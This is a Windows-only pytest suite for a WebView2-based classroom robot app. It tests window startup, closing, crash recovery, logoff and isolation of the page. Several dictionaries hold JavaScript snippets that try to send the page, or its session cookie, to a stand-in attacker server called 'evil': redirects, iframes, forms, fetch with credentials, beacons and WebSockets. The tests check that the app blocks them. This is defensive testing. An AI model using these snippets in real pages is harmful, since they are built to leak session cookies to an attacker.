# Copyright 2026 Sven Danil Borodun (EduBotics). All rights reserved.
#
# Proprietary and confidential. Licensed under the EduBotics End-User
# Licence Agreement; see LICENSE at the repository root.
"""What only Windows and a real WebView2 can show of the app's window (spec C, C4-12a; acceptance 1 to 7, 12, 13): the host as a
process, over the real station with stand-ins for the robot's children (``tools/host_windows_rig.py``)."""

from __future__ import annotations

import atexit
import functools
import importlib.util
import json
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import time

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent / "tools"))
import own_computer  # noqa: E402
from host_windows_rig import (  # noqa: E402
    EAR_TOO, QUIET_S, WITHIN_S, App, has_a_console_on_the_screen, restart_manager, until)
from station_rig import is_alive  # noqa: E402
from edubotics_host import app_window as window  # noqa: E402
from edubotics_host import host, machine as m, texts_de  # noqa: E402
from edubotics_host import webview2_com as com  # noqa: E402

pytestmark = pytest.mark.windows
REPO = Path(__file__).resolve().parents[2]
_SPEC = importlib.util.spec_from_file_location("stage_host", REPO / "native" / "packaging" / "stage_host.py")
stage_host = importlib.util.module_from_spec(_SPEC)
_SPEC.loader.exec_module(stage_host)
LOGOFF = 0x80000000


@functools.cache
def _package() -> Path:
    """Microsoft's package, once for all test files: ``stage_host.package`` takes nothing out of it that ``webview2.pin`` does not name."""
    folder = Path(tempfile.mkdtemp(prefix="edubotics-webview2-"))
    atexit.register(shutil.rmtree, folder, ignore_errors=True)
    url = json.loads(stage_host.PIN.read_text("utf-8"))["url"]
    fetches = "import shutil, sys, urllib.request; shutil.copyfileobj(urllib.request.urlopen(sys.argv[1], timeout=60), open(sys.argv[2], 'wb'))"
    ran = subprocess.run([sys.executable, "-X", "utf8", "-c", fetches, url, str(folder / "package")], env=own_computer.way_out(),
                         capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=300)
    assert ran.returncode == 0, ran.stderr
    return folder / "package"


@pytest.fixture(scope="module")
def parts(tmp_path_factory) -> Path:
    """What C7-01's build stages, out of Microsoft's package; and the table of numbers and its licence are that package's: the file that
    carries Microsoft's notice holds nothing else (``test_native_protocol_headers.py::GENERATED``)."""
    folder = tmp_path_factory.mktemp("staged") / "host"
    with stage_host.package(_package()) as bag:
        stage_host.stage(bag, folder)
        stage_host.check_api(bag)
    return folder


@pytest.fixture
def app(tmp_path, parts):
    made = []

    def make(**orders) -> App:
        made.append(App(tmp_path, parts, **orders))
        return made[-1]
    yield make
    for each in made:
        print(each.story())                      # shown for a red test alone: nothing else of it comes home from the leg
        each.__exit__(None, None, None)


# ── a lesson ─────────────────────────────────────────────────────────────────────────────────────────────────

def test_a_start_a_second_click_and_the_end(app, record_property):
    """Acceptance 1, 3, 5, 6. The window is there first; the page has no way to call the host; nobody sees a console; the key is on no
    command line and in no log; and at the end nothing is left."""
    import psutil

    ours = app()
    begun = time.monotonic()
    first = ours.start()
    shown = ours.window(first)
    record_property("window_s", round(time.monotonic() - begun, 2))
    assert shown.wait_for(texts_de.PANELS_DE["starting"][0]) and shown.panel()[1] == ()
    hello = ours.ear.wait("hello")
    record_property("page_s", round(time.monotonic() - begun, 2))
    until(lambda: shown.panel() == ((), ()), "the panel is still there")
    assert hello["url"].startswith(f"http://127.0.0.1:{ours.port}/?_v=") and hello["fresh"] and hello["language"].startswith("de")
    assert hello["bridge"] == "undefined", "pywebview put functions into every page"
    page, lines = ours.alive(), ours.log().count("\n")
    ours.order("chrome.webview.postMessage('x'); chrome.webview.postMessage({close: true})")
    assert ours.alive() == page and ours.log().count("\n") == lines, "WebView2 gives every page that function; here nobody hears it"
    assert json.loads(hello["host"]) == {"pi": False, "station": "windows"}
    family = [psutil.Process(first.pid), *psutil.Process(first.pid).children(recursive=True)]
    assert len(family) > 5 and not [each for each in family if has_a_console_on_the_screen(each.pid)]
    assert not [each for each in family if "__session" in " ".join(each.cmdline())]
    second = ours.start()
    assert second.wait(WITHIN_S) == 0 and len(ours.stations()) == 1 and len(ours.ear.said("hello")) == 1
    shown.x()
    assert first.wait(WITHIN_S) == 0 and ours.ear.said("answer", path="/host/close", status=200)
    psutil.wait_procs(family, WITHIN_S)
    assert not [each for each in family if each.is_running()] and ours.stations() == []
    assert "__session" not in ours.log() and "k=" not in ours.log() and "WebView2" in ours.log()


def test_the_real_command_with_the_real_station(app):
    """``pythonw``, which has no output at all, and the station with the robot's own children on a PC without a robot, under the policy of
    the product's page: its script runs, takes the X and tells the station, and to nobody else it can say a word."""
    ours = app()
    process = ours.start(pythonw=True)
    until(lambda: ours.window(process).panel() == ((), ()), "the page is not shown")
    ours.window(process).x()
    assert process.wait(WITHIN_S) == 0
    until(lambda: ours.stations() == [], "the station is still there")
    assert ours.ear.heard == []


def test_an_x_before_the_page_is_there_closes_and_asks_nothing(app):
    """Nobody can have started anything yet, so there is nothing to ask about (run 51699759560 asked, and waited for an answer)."""
    ours = app()
    process = ours.start()
    ours.window(process).x()
    assert process.wait(WITHIN_S) == 0 and ours.ear.said("x") == []
    until(lambda: ours.stations() == [], "the station is still there")


def test_the_student_stays_and_the_last_one_does_not(app):
    """What the page keeps is there after a restart of the station, with no word to forget; the next start of the app brings that word."""
    ours = app()
    process = ours.up()
    ours.order("localStorage.setItem('kept', 'draft')")
    ours.stations()[0].kill()
    hello = ours.ear.wait("hello", 1)
    assert (hello["kept"], hello["fresh"]) == ("draft", "")
    process.kill()
    process.wait(30)
    until(lambda: ours.stations() == [], "the station outlived its host for good")
    ours.up()
    assert ours.ear.said("hello")[2]["fresh"] not in ("", ours.ear.said("hello")[0]["fresh"])


# ── the page stays where it is ───────────────────────────────────────────────────────────────────────────────

ATTACKS = {
    "href": "location.href = evil + 'href'",
    "replace": "location.replace(evil + 'replace')",
    "link": "const a = document.createElement('a'); a.href = evil + 'link'; document.body.append(a); a.click()",
    "form": "const f = document.createElement('form'); f.method = 'POST'; f.action = evil + 'form'; document.body.append(f); f.submit()",
    "meta": "document.head.insertAdjacentHTML('beforeend', `<meta http-equiv=\"refresh\" content=\"0;url=${evil}meta\">`)",
    "frame": "const f = document.createElement('iframe'); f.src = evil + 'frame'; document.body.append(f)",
    "blank frame": "const f = document.createElement('iframe'); document.body.append(f); f.contentWindow.location = evil + 'blank-frame'",
}


# Two that nobody has seen on a real WebView2 yet (the checker's candidates): what the window alone makes of them is written down, and what
# the page's policy makes of them is the test below.
DEEPER = {
    "sandboxed frame": "const f = document.createElement('iframe'); f.sandbox = 'allow-scripts'; "
                       "f.srcdoc = `<script>location = '${evil}sandboxed'<` + '/script>'; document.body.append(f)",
    "frame in a frame": "const f = document.createElement('iframe'); document.body.append(f); const g = f.contentDocument.createElement('iframe'); "
                        "g.src = evil + 'frame-in-a-frame'; f.contentDocument.body.append(g)",
}


def test_nothing_of_ours_leaves_with_a_page_that_wants_away(app, record_property):
    """Acceptance 3, and the conductor's fourth condition: the page stays, and the other server hears nothing at all, no request, no
    address of ours, no cookie. One after the other on one page, which has to be the same in the end. By the window alone: the page has no
    policy here."""
    ours = app()
    process = ours.up()
    page = ours.alive()
    for name, js in ATTACKS.items():
        ours.order(js)
        time.sleep(QUIET_S)
        assert ours.ear.evil() == [], name
        assert ours.alive() == page, name
        assert ours.window(process).panel() == ((), ()), name
    record_property("held", ours.log().count("wanted to go somewhere else"))
    assert ours.log().count("wanted to go somewhere else") >= 5, "it did want to"
    for js in DEEPER.values():
        ours.order(js)
        time.sleep(QUIET_S)
    record_property("deeper_got_out", [(path, "Cookie" in headers) for path, headers in ours.ear.evil()])
    assert ours.alive() == page


# What a page loads or tells without going anywhere: the window is not asked about these. The page's own policy refuses them.
LOADS = {
    "image": "new Image().src = evil + 'image'",
    "fetch": "fetch(evil + 'fetch', {credentials: 'include', mode: 'no-cors'}).catch(() => {})",
    "socket": "new WebSocket(evil.replace('http', 'ws') + 'socket')",
    "beacon": "navigator.sendBeacon(evil + 'beacon', 'x')",
    "script": "const s = document.createElement('script'); s.src = evil + 'script'; document.body.append(s)",
    "style": "const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = evil + 'style'; document.head.append(l)",
    "video": "const v = document.createElement('video'); v.src = evil + 'video'; document.body.append(v)",
}


def test_another_program_of_this_pc_hears_nothing_of_the_page(app, record_property):
    """The checker's F5. A cookie knows no port: whatever the page loads from another one of 127.0.0.1 would bring the window's session."""
    ours = app()
    ours.up(values={"PAGE_POLICY": EAR_TOO % ours.ear.port})
    page = ours.alive()
    for name, js in {**LOADS, "frame": ATTACKS["frame"], "form": ATTACKS["form"]}.items():
        before = len(ours.ear.said("refused"))
        ours.order(js)
        ours.ear.wait("refused", before)
        assert ours.ear.evil() == [], name
    for name, js in DEEPER.items():
        ours.order(js)
        time.sleep(QUIET_S)
        assert ours.ear.evil() == [], name
    assert ours.alive() == page
    record_property("refused_by", [each["by"] for each in ours.ear.said("refused")])


def test_the_control_without_the_policy_it_hears_the_session(app, record_property):
    ours = app()
    ours.up()
    got_out = {}
    for name, js in LOADS.items():
        before = len(ours.ear.evil())
        ours.order(js)
        until(lambda: len(ours.ear.evil()) > before, f"{name} is no attack")
        got_out[name] = "edubotics_host_session" in ours.ear.evil()[before][1].get("Cookie", "")
    record_property("with_the_cookie", got_out)
    assert any(got_out.values()), got_out


def test_a_box_of_the_page_s_own_holds_nobody_up(app):
    """„Website verlassen?“: the browser asks it before it says that the page wants away, and the page stands still behind it. The other
    server hears nothing, and the X still leads to an end: the page cannot answer, so the window asks."""
    ours = app()
    process = ours.up()
    ours.order("window.onbeforeunload = () => 'x'; location.href = evil + 'beforeunload'")
    time.sleep(QUIET_S)
    shown = ours.window(process)
    shown.x()
    shown.wait_for(texts_de.PANELS_DE["close question"][0])
    assert ours.ear.evil() == []
    shown.press(window.BUTTON_IDS[m.RELOAD])
    ours.ear.wait("hello", 1)
    until(lambda: shown.panel() == ((), ()), "no new page")
    shown.x()
    assert process.wait(WITHIN_S) == 0


def test_the_control_without_the_rule_every_one_of_them_gets_out(app, record_property):
    """Or the test above says nothing. What the browser sends along then is why nothing may leave: any port of 127.0.0.1 is the same
    site for a cookie."""
    ours = app()
    process = ours.up(more="machine.WINDOWS_MAX = 99; window.Control._is_ours = lambda self, url: True")
    got_out, cookies = {}, set()
    for name, js in ATTACKS.items():
        before, pages = len(ours.ear.evil()), len(ours.ear.said("hello"))
        ours.order(js)
        end = time.monotonic() + 20
        while len(ours.ear.evil()) == before and time.monotonic() < end:
            time.sleep(0.02)
        heard = ours.ear.evil()[before:]
        got_out[name] = bool(heard)
        cookies |= {name for _, headers in heard if "edubotics_host_session" in headers.get("Cookie", "")}
        for each in ours.browser(process, "renderer"):
            each.kill()
        ours.ear.wait("hello", pages)
        until(lambda: ours.window(process).panel() == ((), ()), "no new page")
    record_property("with_the_cookie", sorted(cookies))
    record_property("got_out", got_out)
    assert got_out == dict.fromkeys(ATTACKS, True)


def test_a_new_window_is_none_and_a_link_goes_to_windows(app):
    ours = app()
    process = ours.up()
    page = ours.alive()
    ours.order("window.open('https://example.org/a'); window.open(evil + 'popup'); window.open('about:blank'); window.open('ms-settings:'); "
               "window.open('/kamera_tafel.pdf'); window.open('/'); const a = document.createElement('a'); a.href = 'https://example.org/b'; "
               "a.target = '_blank'; document.body.append(a); a.click()")
    wanted = {"https://example.org/a", str(ours.web / "kamera_tafel.pdf"), "https://example.org/b"}
    until(lambda: wanted <= set(ours.noted("link")), f"{ours.noted('link')}\n{ours.log()}")
    time.sleep(QUIET_S)
    assert set(ours.noted("link")) == wanted and ours.ear.evil() == [] and ours.alive() == page and len(ours.browser(process, "renderer")) >= 1


# ── the X ────────────────────────────────────────────────────────────────────────────────────────────────────

@pytest.mark.parametrize("mind", ["leaves the x", "hangs"])
def test_a_page_that_does_not_take_the_x(app, mind):
    """The window asks itself, in Windows' own controls; Escape goes back; „Trotzdem schließen“ ends the environment first."""
    ours = app()
    process = ours.up()
    ours.order("post('/environment/start')")
    assert ours.ear.wait("answer", path="/environment/start")["status"] == "200"
    ours.order(f"mind = '{mind}'" if mind != "hangs" else "setTimeout(() => { while (true); }, 200)")
    time.sleep(0.5)
    shown = ours.window(process)
    for _ in range(3):
        shown.x()
    above, below = texts_de.PANELS_DE["close question"]
    texts, buttons = shown.wait_for(above)
    assert texts == (above, below, texts_de.ROBOT_DE["runs"]) and set(buttons) == {texts_de.BUTTONS_DE[each] for each in (m.STAY, m.RELOAD, m.CLOSE)}
    assert process.poll() is None and [entry for entry in ours.stage.journal("robot", "starts")]
    shown.press(window.BUTTON_IDS[m.STAY])
    until(lambda: shown.panel() == ((), ()), "the page is not back")
    if mind == "hangs":
        shown.x()
        shown.wait_for(above)
        shown.press(window.BUTTON_IDS[m.RELOAD])
        ours.ear.wait("hello", 1)
        until(lambda: shown.panel() == ((), ()), "no new page")
        ours.order("mind = 'leaves the x'")
    shown.x()
    shown.wait_for(above)
    shown.press(window.BUTTON_IDS[m.CLOSE])
    assert process.wait(WITHIN_S) == 0 and ours.stage.journal("robot", "exits") and ours.stations() == []


# ── what breaks ──────────────────────────────────────────────────────────────────────────────────────────────

@pytest.mark.parametrize("kind", ["", "renderer"])
def test_a_browser_that_dies_costs_the_page_and_not_the_robot(app, record_property, kind):
    """Acceptance 12."""
    ours = app()
    process = ours.up()
    ours.order("post('/environment/start')")
    ours.ear.wait("answer", path="/environment/start")
    station = ours.stations()[0].pid
    for number in (1, 2):
        begun = time.monotonic()
        for each in ours.browser(process, kind):
            each.kill()
        assert ours.ear.wait("hello", number)["fresh"] == "", "the student is still signed in"
        until(lambda: ours.window(process).panel() == ((), ()), "the page is not shown")
        record_property(f"back_s_{number}", round(time.monotonic() - begun, 2))
    assert ours.stations()[0].pid == station and len(ours.stage.journal("robot", "starts")) == 1
    for each in ours.browser(process, kind):
        each.kill()
    above, _ = texts_de.PANELS_DE["page keeps breaking"]
    assert ours.window(process).wait_for(above)[1] == (texts_de.BUTTONS_DE[m.RETRY],)
    ours.window(process).press(window.BUTTON_IDS[m.RETRY])
    ours.ear.wait("hello", 3)


def test_ten_windows_in_a_day(app, record_property):
    """The price of a glue that gives nothing back (``webview2_com.py``): what stays behind in our process, and of the browser, after ten pages that
    broke. The second half counts: the first ones fill what every process keeps anyway."""
    import psutil

    ours = app()
    process = ours.up(more="machine.WINDOWS_MAX = 99")
    host_process, kept = psutil.Process(process.pid), []
    for number in range(1, 11):
        for each in ours.browser(process, "renderer"):
            each.kill()
        ours.ear.wait("hello", number)
        until(lambda: ours.window(process).panel() == ((), ()), "the page is not shown")
        kept.append((round(host_process.memory_info().private / 2 ** 20, 2), host_process.num_handles(), host_process.num_threads()))
    record_property("mb_handles_threads", kept)
    record_property("crash_report_bytes", (ours.root / "logs" / "host-crash.txt").stat().st_size)
    record_property("browser_processes", len(ours.browser(process)) + len(ours.browser(process, "renderer")))
    assert kept[-1][0] - kept[4][0] < 10 and kept[-1][1] - kept[4][1] < 500, kept
    until(lambda: len(ours.browser(process)) == 1 and len(ours.browser(process, "renderer")) <= 2, "old pages live on")


def test_a_station_that_dies(app, record_property):
    """Acceptance 2: something is said within 3 s, and the page comes back by itself."""
    ours = app()
    process = ours.up()
    begun = time.monotonic()
    ours.stations()[0].kill()
    ours.window(process).wait_for(texts_de.PANELS_DE["crashed"][0], 3.0)
    record_property("said_s", round(time.monotonic() - begun, 2))
    ours.ear.wait("hello", 1)
    record_property("back_s", round(time.monotonic() - begun, 2))


def test_a_host_that_is_killed_leaves_nothing_and_the_next_one_waits(app, record_property):
    """Acceptance 6. The station saves what is being recorded (a stand-in that takes three seconds: C4-12b has the real one), and only
    then the next window has a station of its own."""
    ours = app(robot={"finalizes_s": 3.0})
    process = ours.up()
    ours.order("post('/environment/start')")
    ours.ear.wait("answer", path="/environment/start")
    station, children = ours.stations()[0].pid, [entry["pid"] for entry in ours.stage.journal(None, "starts")]
    process.kill()
    begun = time.monotonic()
    second = ours.start()
    ours.window(second).wait_for(texts_de.PANELS_DE["last one"][0])
    ours.ear.wait("hello", 1)
    record_property("next_page_s", round(time.monotonic() - begun, 2))
    assert time.monotonic() - begun >= 2.5 and not is_alive(station) and not [pid for pid in children if is_alive(pid)]
    assert ours.stage.journal("robot", "exits") and "did not come to its own end" in ours.log()


@pytest.mark.parametrize("trouble, panel", [("a file", "webview2 folder"), ("no drive", "webview2 folder"), ("no runtime", "webview2 missing")])
def test_a_window_without_a_browser_says_so_at_once(app, trouble, panel):
    """The browser itself says nothing at all of its folder (run 51690425697: 40 s). The variable that hides the runtime from WebView2 works
    for a standard user, as the leg's is."""
    ours, more = app(), ""
    if trouble == "a file":
        (ours.root / "webview").write_text("x")
    elif trouble == "no drive":
        more = "window.Window.__init__ = (lambda made: lambda self, profile, parts, log: made(self, window.Path('Q:/EduBotics'), parts, log))(window.Window.__init__)"
    elif trouble == "no runtime":
        more = "import os; os.environ['WEBVIEW2_BROWSER_EXECUTABLE_FOLDER'] = r'C:\\nowhere'; start.os = type('Os', (), {'environ': dict(os.environ)})"
    process = ours.start(more=more)
    shown = ours.window(process)
    assert shown.wait_for(texts_de.PANELS_DE[panel][0], 30.0)[0][:2] == texts_de.PANELS_DE[panel], "below it the robot may be spoken of while the station looks at it"
    shown.x()
    assert process.wait(WITHIN_S) == 0


def test_an_arm_that_an_earlier_start_left_is_spoken_of(app):
    """By the robot's own file, and Windows' own sharing of it: first somebody else has the robot, as another account's lesson behind this
    window, then they have let go of it with the arm under power. No page comes that could say so, and the station refuses to start, so nobody
    else looks at the arm."""
    from edubotics_station import kit_state, policy, ports

    ours = app()
    kit = kit_state.KitState(ours.root / "kit", False, policy.Account(ports.user_sid(), ports.account_name()))
    assert kit.take("a test") is None
    process = ours.start(values={"REFUSED": ["Ein Satz.", "planted"]})   # meant
    shown, says = ours.window(process), (texts_de.PANELS_DE["sentence"][0], "Ein Satz.")
    until(lambda: shown.panel()[0] == (*says, texts_de.ROBOT_DE["ends"]), "nothing of a robot somebody has")
    kit.arm.was_left(250.0)
    kit.release()
    until(lambda: shown.panel()[0] == (*says, texts_de.ROBOT_DE["alone"]), "nothing of the arm they left")
    shown.x()
    texts, _ = shown.wait_for(texts_de.PANELS_DE["arm question"][0])
    assert texts[1:] == (texts_de.ROBOT_DE["alone"],)
    shown.press(window.BUTTON_IDS[m.CLOSE])
    assert process.wait(WITHIN_S) == 0


def test_another_session_s_host_is_seen_by_the_lock(app):
    """Acceptance 1, the mutex out of the way: no window of another session can come to the front."""
    ours = app()
    ours.up()
    second = ours.start(more="host.ELSEWHERE_S = 0.5; single_instance.Mutex = type('Mutex', (), {'taken': False})")
    assert second.wait(WITHIN_S) == 0 and ours.noted("box") == [texts_de.RUNS_ELSEWHERE_DE] and len(ours.stations()) == 1


# ── the end of a Windows session ─────────────────────────────────────────────────────────────────────────────

@pytest.mark.parametrize("moment", ["a recording", "a recording that takes longer than Windows gives", "the question", "the end"])
def test_a_logoff(app, record_property, moment):
    """Acceptance 7, as far as a test can ask what Windows asks: a yes at once, and the second answer once the station is gone, in the
    seconds Windows gives. The robot tier takes three of them, as with a recording; or ten, and then the station ends it at four."""
    ours = app(robot={"finalizes_s": 10.0 if "longer" in moment else 3.0})
    process = ours.up()
    ours.order("post('/environment/start')")
    ours.ear.wait("answer", path="/environment/start")
    station, shown = ours.stations()[0].pid, ours.window(process)
    if not moment.startswith("a recording"):
        ours.order("mind = 'leaves the x'" if moment == "the question" else "mind = 'takes the x'")
        shown.x()
        ours.ear.wait("x")
        time.sleep(0.5)
    came, answer, seconds = shown.send(0x11, 0, LOGOFF)
    assert (came, answer) == (True, 1) and seconds < 1.0
    came, _, seconds = shown.send(0x16, 1, LOGOFF)
    record_property("seconds", round(seconds, 2))
    assert came and seconds < host.LOGOFF_S + 1.0 and not is_alive(station)
    assert moment == "the end" or seconds > 2.0, "it waited for the recording"
    assert process.wait(WITHIN_S) == 0


def test_a_setup_program_is_told_no_at_once(app, record_property):
    """It waits for half a minute for a program that says yes and stays (run 51690425697)."""
    ours = app()
    process = ours.up()
    page = ours.alive()
    said = restart_manager(process.pid)
    record_property("restart_manager", said)
    record_property("it_was_asked", "a setup program asked" in ours.log())       # not in a session without a desktop: 5, access denied
    assert said["shutdown"] in (351, 5) and said["seconds"] < 10.0 and ours.alive() == page


# ── the glue on the real thing ───────────────────────────────────────────────────────────────────────────────

def test_an_error_in_a_handler_is_written_down_and_the_window_lives(app):
    ours = app()
    ours.up(more="window.Control._on_new_window = lambda self, args: 1 // 0")
    page = ours.alive()
    ours.order("window.open('https://example.org/')")
    until(lambda: "ZeroDivisionError" in ours.log(), "not in the log")
    assert ours.alive() == page


def test_text_goes_both_ways_through_real_memory():
    """``CoTaskMemAlloc`` and ``CoTaskMemFree`` as the browser and we use them, and the same with nothing."""
    import ctypes

    out = ctypes.c_void_p()
    for text in ("", "de-DE", "größer als 7 €", "x" * 5000):
        assert com.give_text(text, ctypes.addressof(out)) == com.S_OK and com.take_text(out.value) == text
    assert com.take_text(None) == ""


def test_the_lock_is_seen_through_a_scanner_that_reads_the_file(tmp_path):
    """A byte far behind the content is locked, not the file: whoever only reads it is no second window."""
    from edubotics_host.single_instance import HostLock

    lock = HostLock(tmp_path / "run" / "host.lock")
    assert lock.take() and (tmp_path / "run" / "host.lock").read_bytes() == b"running" and not HostLock(tmp_path / "run" / "host.lock").take()
    lock.over()
    assert (tmp_path / "run" / "host.lock").read_bytes() == b""
